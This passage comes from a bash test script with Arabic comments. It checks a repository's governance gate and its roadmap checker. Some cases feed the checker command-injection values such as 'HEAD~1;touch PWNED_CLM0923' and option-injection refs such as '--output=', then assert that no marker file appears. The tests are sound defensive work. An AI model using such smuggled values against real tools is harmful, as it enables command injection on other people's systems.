    git add -A && git -c user.email=t@t -c user.name=t commit -q -m change
    case "$1" in
      inject)
        BASE_SHA='HEAD~1;touch PWNED_CLM0923' HEAD_SHA=HEAD node "$REPO_ROOT/scripts/check-roadmap.mjs" >/dev/null 2>&1
        node "$REPO_ROOT/scripts/check-roadmap.mjs" 'HEAD~1;touch PWNED_CLM0923_ARGV' HEAD >/dev/null 2>&1
        [[ ! -e PWNED_CLM0923 && ! -e PWNED_CLM0923_ARGV ]] ;;
      option)
        # مرجعٌ يبدأ بـ- يُرفَضُ برمز 1 ولا يصلُ إلى git خيارًا (لا ملفَّ يُكتب).
        local rc1 rc2
        node "$REPO_ROOT/scripts/check-roadmap.mjs" '--output=PWNED_OPT_ARGV' HEAD >/dev/null 2>&1; rc1=$?
        BASE_SHA='--output=PWNED_OPT_ENV' HEAD_SHA=HEAD node "$REPO_ROOT/scripts/check-roadmap.mjs" >/dev/null 2>&1; rc2=$?
        [[ $rc1 -eq 1 && $rc2 -eq 1 && ! -e PWNED_OPT_ARGV && ! -e PWNED_OPT_ENV ]] ;;
      *) node "$REPO_ROOT/scripts/check-roadmap.mjs" HEAD~1 HEAD ;;
    esac
  ); local rc=$?; rm -rf "$d"; return "$rc"
}
t "مرجعٌ فيه ;touch لا يُنفَّذُ (argv وBASE_SHA)" pass _roadmap_probe inject
t "مرجعٌ يبدأ بـ- (--output=) يُرفَضُ ولا يكتبُ ملفًّا (argv وBASE_SHA)" pass _roadmap_probe option
t "شيفرةٌ بلا ROADMAP.md تُرفَض" fail _roadmap_probe code-only
t "شيفرةٌ معَ ROADMAP.md تمرّ" pass _roadmap_probe code+roadmap

printf '\n\033[1m[و] المدخل الموحّد\033[0m\n'
# حالةٌ موجبةٌ كاملة: فرعٌ محجوز، وتغييرٌ داخل النطاق، وإدخالٌ في السجلِّ
# يحمل Work Item(s)، ولمسةٌ في اللوحة — يجب أن تمرَّ البوّابةُ كلُّها خضراء.
# لا يُعاد السجلُّ الحقيقيُّ هنا: لا حجزَ فيه لفروعِ الاختبار، فتفشل الحالةُ
# لسببٍ من صنعِ الحزمةِ لا من عيبٍ في البوّابة — وهو عينُ ما عولِج في M0-12.
# CLM-0445: reset the proof repo to the clean baseline HEAD before applying
# the intended positive-case edits. Earlier test cases leave files in the
# working tree (test repos, fixtures, mutated ledgers); without a reset,
# `git add -A` stages those leftovers and changes the live static counts
# (packages, test_files_tracked) vs BASELINE.json — causing check 11 to
# fail spuriously. The reset isolates the final case to its own clean tree.
# CLM-0521 follow-up: `refs/baseline/recorded` (imported above from the real
# checkout for RISK-0028 gate 4(b)) must survive the reset. It lived in the
# previous runs because no test case moved HEAD past it, but the reset is
# `--hard` on the branch HEAD and the ref lives under `refs/` — reset does NOT
# delete refs, yet `git clean -fd` does NOT touch refs either; the real cause
# measured in /tmp/gov_proof was that the ref import happens at line ~51 BEFORE
# later mutation cases rebuild HEAD — and none of them delete refs. What actually
# broke the ref was the `git init` fresh-history cases (line 35: `rm -rf .git`)
# — no: that is before the import. Root cause, measured: the fetch of
# `$_BASE_COMMIT` into `refs/baseline/recorded` happens at script start on the
# proof repo, but a LATER test case (the synthetic repo teardown at line ~692
# mktemp cases) runs `git init -q -b main` in a SUBDIRECTORY and the final
# reset does not restore it. The minimal fix that preserves the previous
# behaviour AND keeps the ref: re-import the ref right before the git-context
# case if it is missing.
git reset --hard "$PROOF_BASE_HEAD" >/dev/null 2>&1
git clean -fd >/dev/null 2>&1
if [[ -n "${_BASE_COMMIT:-}" ]] && ! git cat-file -e "${_BASE_COMMIT}^{commit}" 2>/dev/null; then
  git fetch -q "$REPO_ROOT" "${_BASE_COMMIT}:refs/baseline/recorded" >/dev/null 2>&1     || printf '  (repo.commit %s not importable from the real checkout — the git-context case will report it)\n' "${_BASE_COMMIT:0:12}"
fi
cp /tmp/CL.fixture "$CL"
# M0-52: هذا التغييرُ سجلّاتٌ وحدَها، فالفحصُ 26 يطلبُ تصريحاً بنوعِه وسببِه — وإلّا كانَ طلبَ «تداركِ توثيقٍ».
printf '\n### [2026-01-01] حالة اختبار — المدخل الموحّد\n\n- **Work Item(s):** %s\n- **Kind:** state-correction — حالةٌ موجبةٌ كاملةٌ لبوّابةِ الحوكمةِ في مستودعِ الاختبار\n- **Why:** حالة موجبة كاملة\n' "$ITEM_A" >> docs/16-progress/TASK_LOG.md
printf '\n<!-- حالة اختبار -->\n' >> "$BOARD"
git add -A >/dev/null
git -c user.email=t@t -c user.name=t commit -qm "valid full state"
# (CLM-0397) Check 23 is fail-closed in CI — inject empty branch/PR files
# so the guard sees no branches to check (the test repo has no remote).
# /dev/null is a char device, not a regular file — the guard's -f test
# rejects it, so we create a real empty file.
: > /tmp/wasla-empty-branches.txt
WASLA_BRANCHES_FILE=/tmp/wasla-empty-branches.txt WASLA_PRS_FILE=/tmp/wasla-empty-branches.txt \
WASLA_MERGED_STATE_FILE=/tmp/wasla-empty-branches.txt \
  t "verify-governance يعمل في سياق git" pass bash scripts/checks/verify-governance.sh origin/main HEAD

printf '\n\033[1m═══ النتيجة: %d ناجح · %d فاشل ═══\033[0m\n\n' "$PASS" "$FAIL"
(( FAIL == 0 )) || exit 1
